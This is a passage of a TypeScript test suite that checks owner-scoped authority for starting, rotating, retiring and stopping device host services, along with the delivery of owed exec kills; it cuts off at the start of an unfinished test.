    expect.objectContaining({ op: "service.request", name, timeoutMs: 90_000 }),
  ]);
  expect(sent.outcome.ok).toBe(true);
  // the same entry starts nothing
  await s.silent(() =>
    s.as(authority)((p, sig) => p.ensureService?.(s.h, seamSpec(name), { rules: seamRules }, sig)),
  );
});

it("replaces a retired host service only with its recorded spec, as the owner", async () => {
  const s = await seam();
  const name = deviceServiceId("local-agents", "rotated");
  const digest = deviceServiceFilesDigest(seamFiles);
  const placementId = randomUUID();
  await db
    .insertInto("device_service_placements")
    .values({
      org_id: orgId,
      device_id: s.x.deviceId,
      account_id: s.owner,
      machine_id: s.x.m.machineId,
      epoch: s.x.m.consent.epoch,
      extension: "local-agents",
      service: "rotated",
      placement_id: placementId,
      generation: 1,
      digest,
      spec: JSON.stringify({ service: name, digest }),
      status: "retired",
      install_dispatched_at: new Date(),
    })
    .execute();
  const rotation = {
    orgId,
    deviceId: s.x.deviceId,
    extension: "local-agents",
    service: "rotated",
    placementId,
    spec: { service: name, digest },
  };
  const authority = await scoped(() => grantRotationAuthority(s.kdb, rotation));
  if (!authority) throw Error("Expected the placement's owner");
  const started = await s.drive(
    () =>
      s.as(authority)((p, sig) =>
        p.ensureService?.(s.h, seamSpec(name), { rules: seamRules }, sig),
      ),
    { "service.ensure": seamStatus(name) },
  );
  expect(started.bodies).toEqual([expect.objectContaining({ op: "service.ensure" })]);
  expect(started.outcome.ok).toBe(true);
  // other files, or another service: refused before the machine
  const other = seamSpec(name, { "main.js": Uint8Array.from([1]) });
  await s.silent(() =>
    s.as(authority)((p, sig) => p.ensureService?.(s.h, other, { rules: seamRules }, sig)),
  );
  await s.silent(() =>
    s.as(authority)((p, sig) =>
      p.ensureService?.(s.h, seamSpec("local-agents.other"), { rules: seamRules }, sig),
    ),
  );
  // an ordinary stop is never replaced
  await db
    .updateTable("device_service_placements")
    .set({ status: "stopped" })
    .where("org_id", "=", orgId)
    .where("placement_id", "=", placementId)
    .execute();
  expect(await scoped(() => grantRotationAuthority(s.kdb, rotation))).toBeNull();
  await s.silent(() =>
    s.as(authority)((p, sig) => p.ensureService?.(s.h, seamSpec(name), { rules: seamRules }, sig)),
  );
  // a retired placement never handed to the machine ran nothing: no replacement either
  await db
    .updateTable("device_service_placements")
    .set({ status: "retired", install_dispatched_at: null })
    .where("org_id", "=", orgId)
    .where("placement_id", "=", placementId)
    .execute();
  expect(await scoped(() => grantRotationAuthority(s.kdb, rotation))).toBeNull();
});

it("never restarts a service after the owner's retirement or a seal of an unsent install", async () => {
  const s = await seam();
  const digest = deviceServiceFilesDigest(seamFiles);
  const app = b.app;
  const worker = new GrantWorker(
    app.get(KernelDb),
    app.get(TransactionHost),
    app.get(OutboxService),
    app.get(PermissionCeilingWrites),
    app.get(DeviceProviders),
    app.get(HostPlacements),
    emergencyStop(),
  );
  const place = async (service: string, status: "ready" | "installing", dispatched: boolean) => {
    const placementId = randomUUID();
    const name = deviceServiceId("local-agents", service);
    await db
      .insertInto("device_service_placements")
      .values({
        org_id: orgId,
        device_id: s.x.deviceId,
        account_id: s.owner,
        machine_id: s.x.m.machineId,
        epoch: s.x.m.consent.epoch,
        extension: "local-agents",
        service,
        placement_id: placementId,
        generation: 1,
        digest,
        spec: JSON.stringify({ service: name, digest }),
        status,
        install_dispatched_at: dispatched ? new Date() : null,
      })
      .execute();
    const key = { orgId, deviceId: s.x.deviceId, extension: "local-agents", service, placementId };
    const status_ = async () =>
      (
        await db
          .selectFrom("device_service_placements")
          .select("status")
          .where("org_id", "=", orgId)
          .where("placement_id", "=", placementId)
          .executeTakeFirstOrThrow()
      ).status;
    /** The rotation job for this placement: it must send nothing to the machine. */
    const rotate = async () => {
      const ran = await s.drive(() => worker.process({ kind: "rotate", ...key } as GrantJob), {});
      expect(ran.bodies).toEqual([]);
      expect(ran.outcome.ok).toBe(true);
      expect(
        await scoped(() =>
          grantRotationAuthority(s.kdb, { ...key, spec: { service: name, digest } }),
        ),
      ).toBeNull();
    };
    return { key, status: status_, rotate };
  };
  const tx = <T>(fn: () => Promise<T>) => scoped(() => app.get(TransactionHost).run(fn));
  // the owner archives the owed stop of a running placement: an ordinary stop, never a rotation
  const ready = await place("archived", "ready", true);
  await tx(() =>
    retireBindings(
      db,
      app.get(OutboxService),
      { orgId, deviceId: s.x.deviceId, accountId: s.owner },
      {
        detachedId: null,
        enrollmentDebts: [],
        bindings: [],
        placements: [
          {
            machine_id: s.x.m.machineId,
            epoch: s.x.m.consent.epoch,
            placement_id: ready.key.placementId,
            generation: 1,
            status: "ready",
            extension: "local-agents",
            service: "archived",
          },
        ],
      } as never,
    ),
  );
  expect(await ready.status()).toBe("stopped");
  await ready.rotate();
  // a superseded install never handed to the machine ends stopped, not sealed for replacement
  const unsent = await place("unsent", "installing", false);
  await tx(() => sealPlacement(db, app.get(OutboxService), unsent.key, "digest_changed"));
  expect(await unsent.status()).toBe("stopped");
  await unsent.rotate();
});

it("starts an approved host service once, from its claimed decision, as the owner", async () => {
  const s = await seam();
  const spec = seamSpec("approved");
  const plan = hostPlan(
    {
      extension: "local-agents",
      services: ["approved"],
      hostServices: ["approved"],
      sha256: "0".repeat(64),
      revision: 1,
    } as never,
    spec,
  );
  const { machineId } = s.x.m;
  const epoch = s.x.m.consent.epoch;
  await sql`insert into capybara.device_owner_consents(id,org_id,device_id,account_id,machine_id,epoch,kind,service,files_digest,decision)
    values(${randomUUID()},${orgId},${s.x.deviceId},${s.owner},${machineId},${epoch},'hostServices',null,null,'{}'),
      (${randomUUID()},${orgId},${s.x.deviceId},${s.owner},${machineId},${epoch},'service',${plan.service},${plan.digest},'{}')`.execute(
    raw,
  );
  const decide = async (decision: unknown) => {
    const id = randomUUID();
    await db
      .insertInto("device_host_decisions")
      .values({
        id,
        org_id: orgId,
        device_id: s.x.deviceId,
        account_id: s.owner,
        kind: "start",
        scope: JSON.stringify({ ...plan, machineId, epoch, ceilingRevision: 1, revisions: [] }),
        decision: JSON.stringify(decision),
        expires_at: new Date(Date.now() + 600_000),
        closed_at: new Date(),
      })
      .execute();
    return id;
  };
  const intents = b.app.get(HostIntents);
  const intentId = await decide({ actor: s.owner, allow: true });
  const claimed = await scoped(() => intents.claim(orgId, intentId));
  if (!claimed) throw Error("Expected the claimed decision");
  // a duplicate dispatch claims nothing: the start runs once
  expect(await scoped(() => intents.claim(orgId, intentId))).toBeUndefined();
  const intent = {
    orgId,
    deviceId: s.x.deviceId,
    intentId,
    dispatchedAt: claimed.dispatchedAt,
    spec: { service: plan.service, digest: plan.digest },
  };
  const authority = await scoped(() => hostIntentAuthority(s.kdb, intent));
  if (!authority) throw Error("Expected the approving owner");
  const ensure = (files?: Record<string, Uint8Array>) =>
    s.as(authority)((p, sig) =>
      p.ensureService?.(s.h, seamSpec(plan.service, files), { rules: seamRules }, sig),
    );
  const started = await s.drive(() => ensure(), { "service.ensure": seamStatus(plan.service) });
  expect(started.bodies).toEqual([expect.objectContaining({ op: "service.ensure" })]);
  // A name-only probe cannot reach another service or carry a launch payload.
  for (const probe of [nameOnlySpec("local-agents.other"), seamSpec(plan.service)]) {
    await s.silent(() =>
      s.as(authority)((p, sig) =>
        p.ensureService?.(s.h, probe, { ifRunning: true, rules: seamRules }, sig),
      ),
    );
  }
  // another digest: refused before the machine
  await s.silent(() => ensure({ "main.js": Uint8Array.from([1]) }));
  // another account's or a refused decision never yields the owner
  for (const decision of [
    { actor: randomUUID(), allow: true },
    { actor: s.owner, allow: false },
  ]) {
    const other = await decide(decision);
    expect(
      await scoped(() =>
        hostIntentAuthority(s.kdb, { ...intent, intentId: other, dispatchedAt: new Date() }),
      ),
    ).toBeNull();
  }
  // a revoked consent, an expired decision, then a removed owner: dropped, and the held
  // authority's next call ends at its check
  const revoke = sql`update capybara.device_owner_consents set revoked_at = now(), revoked_reason = 'owner'
    where org_id = ${orgId} and device_id = ${s.x.deviceId} and kind = 'service'`;
  await revoke.execute(raw);
  expect(await scoped(() => hostIntentAuthority(s.kdb, intent))).toBeNull();
  await s.silent(() => ensure());
  await sql`update capybara.device_owner_consents set revoked_at = null, revoked_reason = null
    where org_id = ${orgId} and device_id = ${s.x.deviceId}`.execute(raw);
  expect(await scoped(() => hostIntentAuthority(s.kdb, intent))).not.toBeNull();
  await db
    .updateTable("device_host_decisions")
    .set({ expires_at: new Date(Date.now() - 1000) })
    .where("org_id", "=", orgId)
    .where("id", "=", intentId)
    .execute();
  expect(await scoped(() => hostIntentAuthority(s.kdb, intent))).toBeNull();
  await s.silent(() => ensure());
  await db
    .updateTable("device_host_decisions")
    .set({ expires_at: new Date(Date.now() + 600_000) })
    .where("org_id", "=", orgId)
    .where("id", "=", intentId)
    .execute();
  await sql`delete from capybara.memberships where org_id = ${orgId} and account_id = ${s.owner}`.execute(
    raw,
  );
  expect(await scoped(() => hostIntentAuthority(s.kdb, intent))).toBeNull();
  await s.silent(() => ensure());
});

/** Suspends the seam's device as the idle sweep does, optionally after a failed resume. */
async function suspendSeam(s: Awaited<ReturnType<typeof seam>>, pending = false) {
  const limits = { mode: "auto", network: { kind: "open-public", hosts: [] } };
  await db
    .updateTable("device_instances")
    .set({
      status: "suspended",
      instance_limits: JSON.stringify({
        ...limits,
        networkGeneration: 0,
        ...(pending && { pending: limits }),
      }),
    })
    .where("org_id", "=", orgId)
    .where("device_id", "=", s.x.deviceId)
    .execute();
}

/** An owner-approved start of `name`: the authority its job is given, and its one use. */
async function approvedStart(s: Awaited<ReturnType<typeof seam>>, name: string) {
  const spec = { ...seamSpec(name), host: true as const };
  const plan = hostPlan(
    {
      extension: "local-agents",
      services: [name],
      hostServices: [name],
      sha256: "0".repeat(64),
      revision: 1,
    } as never,
    spec,
  );
  const { machineId } = s.x.m;
  const epoch = s.x.m.consent.epoch;
  await sql`insert into capybara.device_owner_consents(id,org_id,device_id,account_id,machine_id,epoch,kind,service,files_digest,decision)
    values(${randomUUID()},${orgId},${s.x.deviceId},${s.owner},${machineId},${epoch},'hostServices',null,null,'{}'),
      (${randomUUID()},${orgId},${s.x.deviceId},${s.owner},${machineId},${epoch},'service',${plan.service},${plan.digest},'{}')`.execute(
    raw,
  );
  const intentId = randomUUID();
  await db
    .insertInto("device_host_decisions")
    .values({
      id: intentId,
      org_id: orgId,
      device_id: s.x.deviceId,
      account_id: s.owner,
      kind: "start",
      scope: JSON.stringify({ ...plan, machineId, epoch, ceilingRevision: 1, revisions: [] }),
      decision: JSON.stringify({ actor: s.owner, allow: true }),
      expires_at: new Date(Date.now() + 600_000),
      closed_at: new Date(),
    })
    .execute();
  const claimed = await scoped(() => b.app.get(HostIntents).claim(orgId, intentId));
  if (!claimed) throw Error("Expected the claimed decision");
  const authority = await scoped(() =>
    hostIntentAuthority(s.kdb, {
      orgId,
      deviceId: s.x.deviceId,
      intentId,
      dispatchedAt: claimed.dispatchedAt,
      spec: { service: plan.service, digest: plan.digest },
    }),
  );
  if (!authority) throw Error("Expected the approving owner");
  const use = (as: DeviceCallAuthority) => () =>
    s.sandbox.withDeviceServices(
      {
        orgId,
        deviceId: s.x.deviceId,
        holderConversationId: null,
        actor: { accountId: s.owner, conversationId: null },
        authority: as,
      } as never,
      () => {},
      async (h, p, sig) => {
        await p.ensureService?.(
          h,
          nameOnlySpec(plan.service),
          { ifRunning: true, rules: seamRules },
          sig,
        );
        return p.ensureService?.(
          h,
          { ...seamSpec(plan.service), host: true },
          { rules: seamRules, placement: { placementId: randomUUID(), generation: 1 } },
          sig,
        );
      },
      AbortSignal.timeout(20_000),
    );
  return { plan, authority, use };
}

it("retires a suspended local host without resuming it and only on the exact receipt", async () => {
  const s = await seam(true);
  const { deviceId } = s.x;
  const { machineId } = s.x.m;
  const extension = "local-agents";
  const service = "agents";
  const placementId = randomUUID();
  const key = { orgId, deviceId, extension, service, placementId };
  const plan = hostPlan(
    {
      extension,
      services: [service],
      hostServices: [service],
      sha256: "0".repeat(64),
      revision: 1,
    } as never,
    { ...seamSpec(service), host: true },
  );
  await db
    .insertInto("device_service_placements")
    .values({
      org_id: orgId,
      device_id: deviceId,
      account_id: s.owner,
      machine_id: machineId,
      epoch: s.x.m.consent.epoch,
      extension,
      service,
      placement_id: placementId,
      generation: 1,
      digest: plan.digest,
      spec: JSON.stringify(plan),
      status: "sealed",
      install_dispatched_at: new Date(),
    })
    .execute();
  await suspendSeam(s);
  const stop = { service: plan.service, machineId, placementId };
  const retire = () => b.app.get(HostPlacements).retire(key);
  const status = async () =>
    (
      await db
        .selectFrom("device_service_placements")
        .select("status")
        .where("org_id", "=", orgId)
        .where("placement_id", "=", placementId)
        .executeTakeFirstOrThrow()
    ).status;
  const bad = await s.drive(retire, { "service.stopHost": { ...stop, placementId: randomUUID() } });
  expect(bad.bodies).toEqual([{ op: "service.stopHost", ...stop }]);
  expect(bad.outcome.ok).toBe(false);
  expect(await status()).toBe("retiring");
  const result = await s.drive(retire, { "service.stopHost": stop });
  expect(result.bodies).toEqual([{ op: "service.stopHost", ...stop }]);
  expect(result.outcome).toEqual({ ok: true, value: true });
  expect(await status()).toBe("retired");
  const instance = await db
    .selectFrom("device_instances")
    .select("status")
    .where("org_id", "=", orgId)
    .where("device_id", "=", deviceId)
    .executeTakeFirstOrThrow();
  expect(instance.status).toBe("suspended");
});

// P8 acceptance: the approved start reached a device the idle sweep had suspended.
it("wakes a suspended device for the start its owner approved", async () => {
  const s = await seam();
  const start = await approvedStart(s, "wake");
  await suspendSeam(s);
  const started = await s.drive(start.use(start.authority), {
    resume: { state: "resumed" },
    "service.ensure": seamStatus(start.plan.service),
  });
  expect(started.outcome).toMatchObject({ ok: true });
  expect(started.bodies).toMatchObject([
    { op: "resume" },
    { op: "service.ensure", ifRunning: true },
    { op: "service.ensure", host: true, placement: { generation: 1 } },
  ]);
});

it("recovers a suspended device whose earlier resume left its outcome open", async () => {
  const s = await seam();
  const start = await approvedStart(s, "recover");
  await suspendSeam(s, true);
  const started = await s.drive(
    start.use(accountAuthority({ accountId: s.owner, conversationId: null })),
    {
      suspend: null,
      resume: { state: "resumed" },
      "service.ensure": seamStatus(start.plan.service),
    },
  );
  expect(started.outcome).toMatchObject({ ok: true });
  expect(started.bodies.map((x) => x.op)).toEqual([
    "suspend",
    "resume",
    "service.ensure",
    "service.ensure",
  ]);
});

it.each([false, true])(
  "uploads bounded chunks on one owner connection before the single launch (host %s)",
  async (host) => {
    const s = await seam();
    const conversationId = randomUUID();
    await sql`INSERT INTO capybara.conversations (id, org_id, account_id, device_id, kind, external)
    VALUES (${conversationId}, ${orgId}, ${s.owner}, ${s.x.deviceId}, 'external',
      ${JSON.stringify({ extension: "local-agents", targetKey: "codex" })}::jsonb)`.execute(raw);
    const of = (call: "send" | "stop", plugin = "local-agents") =>
      scoped(() =>
        conversationTargetAuthority(s.kdb, {
          orgId,
          deviceId: s.x.deviceId,
          conversationId,
          plugin,
          call,
        }),
      );
    const send = await of("send");
    if (!send) throw Error("Expected the conversation's owner");
    const name = deviceServiceId("local-agents", "agents");
    const files = { "main.js": new Uint8Array(70000).fill(79), empty: new Uint8Array() };
    const filesDigest = deviceServiceFilesDigest(files);
    let next = 0;
    const started = await s.drive(
      () =>
        s.as(send)((p, sig) =>
          p.ensureService?.(
            s.h,
            { ...seamSpec(name, files), ...(host && { host: true as const }) },
            {
              rules: seamRules,
              ...(host && { placement: { placementId: randomUUID(), generation: 1 } }),
            },
            sig,
          ),
        ),
      {
        "service.upload": (body: { id: string; offset: number; data: string }) => {
          expect(body.offset).toBe(next);
          next += Buffer.from(body.data, "base64").length;
          return { id: body.id, next };
        },
        "service.ensure": { ...seamStatus(name), filesDigest },
      },
    );
    expect(started.outcome.ok).toBe(true);
    expect(next).toBe(70000);
    const id = started.bodies[0]?.id;
    expect(started.bodies).toEqual([
      expect.objectContaining({ op: "service.upload", id, filesDigest, name, total: 70000 }),
      expect.objectContaining({ op: "service.upload", id, filesDigest, name, total: 70000 }),
      expect.objectContaining({
        op: "service.ensure",
        filesDigest,
        upload: {
          id,
          files: [
            ["empty", 0],
            ["main.js", 70000],
          ],
        },
      }),
    ]);
    expect(started.bodies[2]?.spec).not.toHaveProperty("files");
  },
);

it("reaches a conversation target's own services by its call kind, as the owner", async () => {
  const s = await seam();
  const conversationId = randomUUID();
  await sql`INSERT INTO capybara.conversations (id, org_id, account_id, device_id, kind, external)
    VALUES (${conversationId}, ${orgId}, ${s.owner}, ${s.x.deviceId}, 'external',
      ${JSON.stringify({ extension: "local-agents", targetKey: "codex" })}::jsonb)`.execute(raw);
  const of = (call: "send" | "stop", plugin = "local-agents") =>
    scoped(() =>
      conversationTargetAuthority(s.kdb, {
        orgId,
        deviceId: s.x.deviceId,
        conversationId,
        plugin,
        call,
      }),
    );
  const send = await of("send");
  if (!send) throw Error("Expected the conversation's owner");
  const name = deviceServiceId("local-agents", "agents");
  const body = Uint8Array.from(Buffer.from("hi"));
  const request = (authority: DeviceCallAuthority, service = name) =>
    s.as(authority)((p, sig) =>
      p.serviceRequest?.(s.h, service, body, { timeoutMs: 5000, signal: sig }),
    );
  const ensure = (authority: DeviceCallAuthority) =>
    s.as(authority)((p, sig) => p.ensureService?.(s.h, seamSpec(name), { rules: seamRules }, sig));
  const started = await s.drive(() => ensure(send), { "service.ensure": seamStatus(name) });
  expect(started.bodies).toEqual([expect.objectContaining({ op: "service.ensure" })]);
  const asked = await s.drive(() => request(send), {
    "service.request": { body: Buffer.from("ok").toString("base64") },
  });
  expect(asked.bodies).toEqual([expect.objectContaining({ op: "service.request", name })]);
  // another plugin's service: refused before the machine
  await s.silent(() => request(send, "browser.browser"));
  // a stop never starts anything
  const stop = await of("stop");
  if (!stop) throw Error("Expected the conversation's owner");
  await s.silent(() => ensure(stop));
  // The local host outlives idle suspension. Only the exact owner stop may reach it.
  await suspendSeam(s);
  // The same 40 s budget covers 5 s plus the 30 s answer margin in every case.
  const rawRequest = async (payload: unknown, service = name) =>
    s.child.work(
      await s.x.capture(40000),
      {
        method: "serviceRequest",
        args: {
          h: s.h,
          name: service,
          body: new TextEncoder().encode(JSON.stringify(payload)),
          timeoutMs: 5000,
        },
      } as never,
      { kind: "account", accountId: s.owner, conversationId },
      40000,
    );
  const exact = { op: "stop", conversationId };
  await s.silent(() => rawRequest({ op: "detect" }));
  await s.silent(() => rawRequest({ ...exact, extra: true }));
  await s.silent(() => rawRequest({ ...exact, conversationId: "invalid" }));
  await s.silent(() => rawRequest(exact, "browser.browser"));
  const control = await s.drive(() => rawRequest(exact), {
    "service.request": { body: Buffer.from("ok").toString("base64") },
  });
  expect(control.outcome).toMatchObject({ ok: true });
  expect(control.bodies).toEqual([expect.objectContaining({ op: "service.request", name })]);
  const interrupt = (authority: DeviceCallAuthority, target = conversationId) =>
    s.sandbox.withTargetStop(
      { orgId, deviceId: s.x.deviceId, authority },
      target,
      5000,
      async (_handle, running, sendStop) => (await running()) && (await sendStop()),
      AbortSignal.timeout(10000),
    );
  await s.silent(() => interrupt(send));
  await s.silent(() => interrupt(stop, randomUUID()));
  const interrupted = await s.drive(() => interrupt(stop), {
    "service.status": seamStatus(name),
    "service.request": { body: Buffer.from("ok").toString("base64") },
  });
  expect(interrupted.outcome).toMatchObject({ ok: true });
  expect(interrupted.bodies).toEqual([
    { op: "service.status", name },
    expect.objectContaining({
      op: "service.request",
      name,
      body: Buffer.from(JSON.stringify({ op: "stop", conversationId })).toString("base64"),
    }),
  ]);
  const row = await db
    .selectFrom("device_instances")
    .select("status")
    .where("org_id", "=", orgId)
    .where("device_id", "=", s.x.deviceId)
    .executeTakeFirstOrThrow();
  expect(row.status).toBe("suspended");
  await instanceStatus(s.x.deviceId, "running");
  // another plugin borrows nothing
  expect(await of("send", "other-target")).toBeNull();
  // the owner changed, then the conversation was deleted: dropped, and the held authority ends
  const other = await accountsFor(db).createLocal({
    login: `o-${randomUUID().slice(0, 8)}`,
    password: PW,
    displayName: "o",
  });
  await sql`update capybara.conversations set account_id = ${other.id}
    where id = ${conversationId}`.execute(raw);
  expect(await of("send")).toBeNull();
  await s.silent(() => request(send));
  await sql`update capybara.conversations set account_id = ${s.owner}, deleted_at = now()
    where id = ${conversationId}`.execute(raw);
  expect(await of("send")).toBeNull();
  await s.silent(() => request(send));
});

it("drops a narrow entry whose owner is disabled or whose org is deleted", async () => {
  const s = await seam();
  const device = { orgId, deviceId: s.x.deviceId };
  const authority = await scoped(() => loopbackRefreshAuthority(s.kdb, device));
  if (!authority) throw Error("Expected the device owner");
  const refresh = () =>
    s.as(authority)((p, sig) =>
      p.ensureService?.(s.h, seamSpec("demo.echo"), { ifRunning: true, rules: seamRules }, sig),
    );
  // the org's deletion leaves the device row standing: the entry still reads the org
  await sql`update capybara.orgs set deleted_at = now() where id = ${orgId}`.execute(raw);
  try {
    expect(await scoped(() => loopbackRefreshAuthority(s.kdb, device))).toBeNull();
  } finally {
    await sql`update capybara.orgs set deleted_at = null where id = ${orgId}`.execute(raw);
  }
  await sql`update capybara.accounts set status = 'disabled' where id = ${s.owner}`.execute(raw);
  expect(await scoped(() => loopbackRefreshAuthority(s.kdb, device))).toBeNull();
  // the held authority ends at its next check: never run as the worker instead
  await s.silent(refresh);
});

/** The worker role's emergency stop, built on this API replica's own parts. */
function emergencyStop() {
  const app = b.app;
  return new ProviderEmergencyStop(
    app.get(KernelDb),
    app.get(TransactionHost),
    app.get(OutboxService),
    app.get(SandboxOperationIntents),
    app.get(LockService),
    new DeviceCleanupAllowance(),
    new DeviceStopHost(
      app.get(KernelDb),
      app.get(DeviceTargets),
      app.get(DialInRelay),
      app.get(DeviceProviders),
    ),
  );
}

it("stops an owed tree on an isolated point through the kernel's direct stop", async () => {
  const s = await seam();
  const tree = await oweTree(s.x.m);
  const job = (await tree.read()).data as GrantJob;
  const viaPoint = vi.spyOn(s.child.point, "stopTree" as never);
  const warn = vi.fn();
  const app = b.app;
  const worker = new GrantWorker(
    app.get(KernelDb),
    app.get(TransactionHost),
    app.get(OutboxService),
    app.get(PermissionCeilingWrites),
    app.get(DeviceProviders),
    app.get(HostPlacements),
    emergencyStop(),
    { warn },
  );
  const stopped = await s.drive(() => worker.process(job), { stopTree: tree.target });
  expect(stopped.bodies).toEqual([{ op: "stopTree", args: tree.target }]);
  expect(stopped.outcome.ok).toBe(true);
  // never tried through the point (it has no lease-free binding and would refuse)
  expect(viaPoint).not.toHaveBeenCalled();
  await tree.check(true);
  expect(warn).not.toHaveBeenCalled();
});

it("keeps an isolated owed tree stop owed, visibly, when nothing can deliver it", async () => {
  const s = await seam();
  const tree = await oweTree(s.x.m);
  const job = (await tree.read()).data as GrantJob;
  // no open stop evidence: no stop clock for the direct stop
  await db
    .updateTable("device_provider_stop_evidence")
    .set({ settled_at: new Date() })
    .where("org_id", "=", orgId)
    .where("source_id", "=", (job as { id: string }).id)
    .execute();
  const warn = vi.fn();
  const app = b.app;
  const worker = new GrantWorker(
    app.get(KernelDb),
    app.get(TransactionHost),
    app.get(OutboxService),
    app.get(PermissionCeilingWrites),
    app.get(DeviceProviders),
    app.get(HostPlacements),
    emergencyStop(),
    { warn },
  );
  const before = requests(s.x.socket).length;
  // returns instead of retrying a refusal forever; the binding stays owed
  await scoped(() => worker.process(job));
  expect(requests(s.x.socket)).toHaveLength(before);
  expect(warn).toHaveBeenCalledWith(
    expect.stringContaining("owed tree stop not deliverable"),
    expect.objectContaining({ deviceId: s.x.deviceId }),
  );
  const binding = await db
    .selectFrom("device_work_bindings")
    .select("status")
    .where("org_id", "=", orgId)
    .where("id", "=", (job as { id: string }).id)
    .executeTakeFirstOrThrow();
  expect(binding.status).toBe("stopping");
});

/**
 * PR2b: a run's exec of `timeoutMs` through the managed use route on the seam. Answers the use's
 * working directory read and returns the exec frame unanswered, with the call's settlement.
 */
async function longExec(
  s: Awaited<ReturnType<typeof seam>>,
  timeoutMs: number,
  signal = AbortSignal.timeout(timeoutMs + 120_000),
) {
  const { use, workspace } = await execUse(s.x);
  const start = requests(s.x.socket).length;
  let settled: { ok: boolean; value?: unknown; error?: unknown } | undefined;
  const ran = scoped(() =>
    managedUseOn(
      b,
      raw,
      use,
      (h, p, _info, sig) =>
        p.exec(h, {
          command: "sleep 3600",
          cwd: workspace,
          timeoutMs,
          maxOutputBytes: 4096,
          signal: sig,
        }),
      signal,
    ),
  ).then(
    (value) => {
      settled = { ok: true, value };
    },
    (error: unknown) => {
      settled = { ok: false, error };
    },
  );
  for (let seen = start; ; seen++) {
    const frame = await waitFor(async () => {
      if (settled) throw Error(`No exec frame: ${String(settled.error ?? "resolved")}`);
      return requests(s.x.socket)[seen];
    });
    if (frame.type !== "req") throw Error("Expected a request");
    const op = (frame.body as { op: string }).op;
    if (op === "exec") return { frame, ran, settled: () => settled };
    if (op !== "stat") throw Error(`Unexpected ${op}`);
    await completedReply(s.x.socket, frame.id, { ok: true, result: { size: 0, isDir: true } });
  }
}

it("runs an isolated exec past the unary bound, to its command's own timeout", async () => {
  const s = await seam();
  const timeoutMs = 120_000;
  const run = await longExec(s, timeoutMs);
  // the machine gets the command's whole bound and its answer margin, past one unary request
  expect(run.frame.deadlineMs).toBeGreaterThan(ISOLATED_UNARY_DEADLINE_MS);
  expect(run.frame.deadlineMs).toBeGreaterThanOrEqual(timeoutMs);
  expect(run.frame.body).toMatchObject({ op: "exec", args: { timeoutMs } });
  await completedReply(s.x.socket, run.frame.id, {
    ok: true,
    result: { exitCode: 0, timedOut: false, stdout: "done", stderr: "", truncated: false },
  });
  await run.ran;
  expect(run.settled()).toMatchObject({ ok: true, value: { exitCode: 0, stdout: "done" } });
});

it.each(["revocation", "disabled owner", "lease loss"] as const)(
  "ends a long isolated exec at a %s, not at its deadline",
  async (loss) => {
    const s = await seam();
    const run = await longExec(s, 600_000);
    if (loss === "revocation")
      await db
        .updateTable("device_machines")
        .set({ revoked_at: new Date() })
        .where("org_id", "=", orgId)
        .where("id", "=", s.x.m.machineId)
        .execute();
    else if (loss === "disabled owner")
      await sql`update capybara.accounts set status = 'disabled' where id = ${s.owner}`.execute(
        raw,
      );
    // the isolated lane goes: the call's lease point loses its child
    else await s.child.close();
    // within a few rechecks, ten minutes before the command's own deadline; the frame may have
    // reached the machine, so the outcome is unknown and the kernel's kill owes the rest
    const ended = await waitFor(async () => run.settled(), 15_000, "the long exec ends");
    expect(ended.ok).toBe(false);
    // nothing further is sent for it
    const count = requests(s.x.socket).length;
    await run.ran;
    expect(requests(s.x.socket)).toHaveLength(count);
  },
);

/** T15: a run's 10-minute exec on the seam, cancelled; its kill is owed. The revoke job is built
 * on the replica that does not hold the socket (background task stores are unused here). */
async function cancelledExec(s: Awaited<ReturnType<typeof seam>>) {
  const cancel = new AbortController();
  const run = await longExec(s, 600_000, cancel.signal);
  const tag = (run.frame.body as { args: { tag: string } }).args.tag;
  const keys = isolatedKeys(s.x.deviceId, s.x.socket.ready.connectionId);
  expect(await s.x.cache.zscore(keys.pending, run.frame.id)).not.toBeNull();
  const seen = requests(s.x.socket).length;
  cancel.abort();
  const ended = await waitFor(async () => run.settled(), 15_000, "the cancelled exec ends");
  expect(ended.ok).toBe(false);
  await run.ran;
  const intent = await waitFor(
    () =>
      db
        .selectFrom("sandbox_operation_intents")
        .select(["operation_id", "state", "revoke_attempt"])
        .where("org_id", "=", orgId)
        .where("tag", "=", tag)
        .where("state", "=", "revoked")
        .executeTakeFirst(),
    15_000,
    "the owed stop",
  );
  const job = new SandboxOperationReconcileJob(
    b.app.get(SandboxOperationIntents),
    b.app.get(DeviceProviders),
    {} as never,
    {} as never,
    b.app.get(SandboxLeases),
  );
  const row = () =>
    db
      .selectFrom("sandbox_operation_intents")
      .select(["state", "revoke_acknowledged", "revoke_attempt"])
      .where("org_id", "=", orgId)
      .where("tag", "=", tag)
      .executeTakeFirstOrThrow();
  const kills = () =>
    requests(s.x.socket)
      .slice(seen)
      .filter((f) => (f.body as { op?: string }).op === "kill");
  /** Runs the job once, answering its kill as stopped. */
  const revoke = async () => {
    const before = kills().length;
    const revoking = scoped(() => job.revoke(intent.operation_id, undefined, orgId));
    const kill = await waitFor(async () => kills()[before], 15_000, "the owed kill");
    expect(kill.body).toStrictEqual({ op: "kill", args: { tags: [tag] } });
    await completedReply(s.x.socket, kill.id, {
      ok: true,
      result: { killed: [tag], stopped: [tag] },
    });
    await revoking;
  };
  return { run, tag, keys, intent, job, row, kills, revoke };
}

it("delivers a cancelled isolated exec's owed kill at once, settles it once and frees its slot", async () => {
  const s = await seam();
  const c = await cancelledExec(s);
  // the owed job is due at once (no backoff, no sweep); the cancelling transaction writes it
  // (enqueueStop), which this row alone does not prove
  const owedJob = await sql<{ run_at: Date | null }>`
    select run_at from capybara.outbox
    where org_id = ${orgId} and job_id = ${`${OPERATION_REVOKE}-${c.intent.operation_id}`}`.execute(
    raw,
  );
  expect(owedJob.rows).toEqual([{ run_at: null }]);
  expect(c.intent.revoke_attempt).toBe(0);
  // run on the replica that does not hold the socket, it sends one kill for this tag only
  await c.revoke();
  // the device confirmed the end: the exec's slot is free before its ten minute deadline
  expect(await s.x.cache.zscore(c.keys.pending, c.run.frame.id)).toBeNull();
  expect(await c.row()).toMatchObject({ state: "revoked", revoke_acknowledged: true });
  // settled once: a duplicate delivery of the job, on either replica, sends nothing
  await scoped(() => c.job.revoke(c.intent.operation_id, undefined, orgId));
  await scoped(() => c.job.revoke(c.intent.operation_id, 0, orgId));
  expect(c.kills()).toHaveLength(1);
});

it("sends an owed isolated kill to a suspended device", async () => {
  const s = await seam();
  const c = await cancelledExec(s);
  await instanceStatus(s.x.deviceId, "suspended");
  await c.revoke();
  expect(await c.row()).toMatchObject({ state: "revoked", revoke_acknowledged: true });
});

it("defers an owed isolated kill behind an exclusive holder, with its slot still charged", async () => {
  const s = await seam();
